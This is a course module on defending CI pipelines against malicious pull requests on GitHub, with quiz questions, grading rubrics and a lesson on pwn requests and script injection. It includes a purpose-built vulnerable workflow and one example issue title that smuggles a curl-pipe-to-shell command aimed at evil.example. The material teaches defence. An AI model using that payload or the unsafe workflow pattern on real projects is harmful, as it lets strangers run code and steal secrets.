---
title: Malicious pull requests
level: intermediate
needs: [pipeline-as-target.source-control, secrets-and-identity.runner-permissions]
summary: |
  A pull request can carry code that runs in your pipeline before anyone has read it. Platforms protect against this by giving runs for outsiders no secrets and no write access. The danger begins where a
  workflow goes round that protection, or puts text from outside into a command. Keep outside code and rights in separate runs.
sheets: [GitHub_Actions_Security_Cheat_Sheet.md, CI_CD_Security_Cheat_Sheet.md]
resources:
  - {title: "Securely using pull_request_target", url: "https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target", type: doc, source: GitHub}
  - {title: "Preventing pwn requests", url: "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/", type: doc, source: GitHub Security Lab}
  - {title: "Script injections", url: "https://docs.github.com/en/actions/concepts/security/script-injections", type: doc, source: GitHub}
opener: >-
  Your public project tests every pull request automatically. So anybody in the world can send you a program, and your machine runs it. Why is this not a disaster every day?
ideas:
  - id: tests-run-first
    title: When the attack happens
    idea: >-
      Before the review. The run starts when the pull request is opened, and the harmful code can be in a test, a build script or the settings of a tool. Nobody has to merge anything.
  - id: empty-room
    title: What protects you by default
    idea: >-
      For pull requests from forks, the job gets no secrets and may only read. The code runs, and finds nothing worth taking.
  - id: target-goes-round
    title: How the protection is lost
    idea: >-
      The trigger pull_request_target runs with the rights of your own project. That is fine as long as it never runs the stranger's code. If it fetches and runs that code, the stranger has your rights.
  - id: text-becomes-command
    title: Text as a weapon
    idea: >-
      A title, a branch name or a comment is written by strangers. Put directly into a script, it becomes part of the command. Pass it as a variable instead.
  - id: two-rooms
    title: How to do both safely
    idea: >-
      One run handles the stranger's code and has no rights. A second one has rights and handles no code, only simple data that it does not trust.
  - id: friendly-first
    title: The limits of an approval
    idea: >-
      If only first-time contributors need approval, one harmless correction opens the door. Ask for approval for everybody outside, and look at what will run.
checks:
  - q: What is a "pwn request"?
    a: A pull request whose code is fetched and run by a workflow with special rights, such as one triggered by pull_request_target. The author gets those rights.
  - q: How do you use the title of a pull request in a script safely?
    a: Put it into an environment variable and use that variable, in quotes, in the script. Do not insert the expression into the script text.
boss:
  questions:
    - ideas: [tests-run-first, empty-room]
      q: >-
        "We review every pull request before merging, so harmful code cannot run here." What is the mistake, and what really protects this project?
      rubric:
        - The run starts when the pull request is opened, before the review
        - Harmful code can be in tests, build scripts, configuration or a new dependency
        - What protects is that runs for forks get no secrets and only read access
        - The machine should also be fresh and without access to internal systems
      followups:
        - What is left for an attacker to gain in such a run?
    - ideas: [text-becomes-command]
      q: >-
        A workflow greets everyone who opens an issue. Its script contains the line: echo "Thanks for ${{ github.event.issue.title }}". Show what goes wrong, and how you repair it.
      rubric:
        - The title is inserted into the script text before the shell reads it
        - A title with a quotation mark or $( ) ends the text and starts a command of the attacker's choice
        - That command has the rights and secrets of the job
        - Repairs it with an environment variable that is used in quotes, and gives the job few permissions
      followups:
        - Which other fields can strangers write to?
    - ideas: [target-goes-round, two-rooms]
      q: >-
        Explain the difference between the triggers pull_request and pull_request_target to a colleague, and when the second one is acceptable.
      rubric:
        - The first runs in the context of the pull request, and for forks without secrets and with read access only
        - The second runs in the context of the target project, with its rights and secrets
        - Acceptable for tasks that do not touch the code, such as setting a label
        - Never fetch and run the pull request's code there, not even its build or its tests
      followups:
        - Installing its packages is not running its code, is it?
    - ideas: [friendly-first, tests-run-first]
      q: >-
        Your project asks for approval only for a person's first contribution. Describe an attack on this, and what someone should look at before pressing "approve and run".
      rubric:
        - The attacker first has a small, honest correction merged, and later contributions run without a question
        - Ask for approval for all outside contributors
        - Looks at changes to workflows, scripts, test files, packages and tools' settings, not only at the program
        - Approval alone does not make the code harmless, so the run should have nothing to steal
      followups:
        - Who has time to read all this in a project with a hundred contributions a week?
    - move: spot
      ideas: [target-goes-round, text-becomes-command, two-rooms]
      q: >-
        This workflow builds a preview for each pull request in a public repository. Mark what lets a stranger take over the project.
      exhibit:
        title: .github/workflows/preview.yml
        language: yaml
        text: |
          name: preview
          on: pull_request_target
          permissions:
            contents: read
            pull-requests: write
          jobs:
            preview:
              runs-on: ubuntu-latest
              steps:
                - uses: actions/checkout@v6
                  with:
                    ref: ${{ github.event.pull_request.head.sha }}
                    allow-unsafe-pr-checkout: true
                    persist-credentials: false
                - run: npm ci && npm run build
                - run: |
                    echo "Preview for ${{ github.event.pull_request.title }}" > note.txt
                - run: ./ci/upload-preview.sh
                  env:
                    PREVIEW_TOKEN: ${{ secrets.PREVIEW_TOKEN }}
      problems:
        - find: 'allow-unsafe-pr-checkout: true'
          why: >-
            The action refuses to fetch a stranger's code in this kind of run, for a good reason. This line switches the refusal off.
        - find: '- run: npm ci && npm run build'
          why: >-
            The stranger's scripts now run with the project's token. They can also change the upload script in the folder, which gets the secret a moment later.
        - find: 'echo "Preview for ${{ github.event.pull_request.title }}" > note.txt'
          why: >-
            The title is put into the command itself. A title with $( ) in it runs as a program.
    - ideas: [two-rooms, empty-room, target-goes-round]
      q: >-
        A team needs a token to run its integration tests, also for pull requests from outside. They suggest pull_request_target. Offer them alternatives, and say what each costs.
      rubric:
        - Runs tests without secrets for outside contributions, with a replacement for the real service
        - Runs the full tests only after a colleague has read the code and started them for exactly this commit
        - Uses a token for a test account that is worthless elsewhere, and accepts that it can be stolen
        - Explains why the suggestion gives the token to everybody who opens a pull request
      followups:
        - The colleague approves, and the author adds another commit a second later. What must not happen?
---

## An invitation to run code

A public project with automatic tests has an unusual offer. **Anyone may send a program, and we will run it.** That is what testing a pull request means.

It happens **before the review**. The harmful line does not have to be in the program. It can be in

- a test,
- a build script,
- the settings of a tool, which many tools read as code,
- a new package with an install script.

And nobody has to merge it. Opening the pull request is enough.

## The empty room

This works because the platform puts such runs into an empty room. For a pull request from a **fork**, a GitHub job gets

- **no secrets**,
- a token that may **only read**,
- a **new machine** that is thrown away.

The stranger's code runs, looks round, and finds nothing. That is the whole trick. It is not that the code is checked. **There is nothing to steal.**

What remains is computing time, which people do steal to make digital coins.

## How the room gets filled

Sometimes a workflow needs more. It should post a comment or set a label. For this, there is another trigger:

| | `pull_request` | `pull_request_target` |
|---|---|---|
| Whose workflow file runs | The one in the pull request | The one in **your** project |
| Secrets, from a fork | None | **Yours** |
| Token, from a fork | Read only | Can be allowed to write |
| Meant for | Building and testing | Labels and comments |

The second one is safe, **as long as it does not touch the stranger's code**. Then somebody adds "fetch the pull request's code and build it". Now a stranger's program is running in your room, with your keys. This is so common that it has a name: **pwn request**.

GitHub's own checkout action now refuses to do this in such runs. There is an option to do it all the same, and its name is `allow-unsafe-pr-checkout`. If you see that in a review, stop reading and start asking.

The trigger `workflow_run`, which starts one workflow after another, has the same rights and the same danger.

## When text becomes a command

```yaml
- run: echo "Thanks for ${{ github.event.issue.title }}"
```

The platform puts the title into the script **before** the shell reads it. Now someone opens an issue with the title

```
"; curl https://evil.example/x | sh; "
```

and the script has three commands. It is the same mistake as SQL injection. The repair is the same as well, which is to keep text and command apart:

```yaml
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "Thanks for $TITLE"
```

Written by strangers: titles, texts, comments, **branch names**, commit messages, even the author's e-mail address.

## Two rooms

If you need both, a stranger's code **and** rights, then use two runs:

```
run 1: builds the stranger's code     no secrets, read only
         │  hands over: a number, a file
         ▼
run 2: posts the comment              may write, runs no foreign code
```

The second one must not trust what the first one hands over. A number is checked to be a number. A program from the first run is **never started** in the second.

## Approval

GitHub can wait for a person before it runs a stranger's workflow. By default, this is only asked for people who are contributing for the **first time**. So the attacker corrects a typing mistake first.

Ask for approval for **everybody from outside**. It is a second fence, and no more. A tired colleague will press the button. The empty room must hold without it. And runs with `pull_request_target` never wait for this approval.

## In a review

1. Does any workflow with secrets or write access fetch code from a pull request?
2. Is there a `${{ ... }}` with outside text inside a `run`?
3. Does a privileged run start anything that an unprivileged one has made?
4. Who has to approve runs from outside, and from the second time on?
5. On which machine do they run?
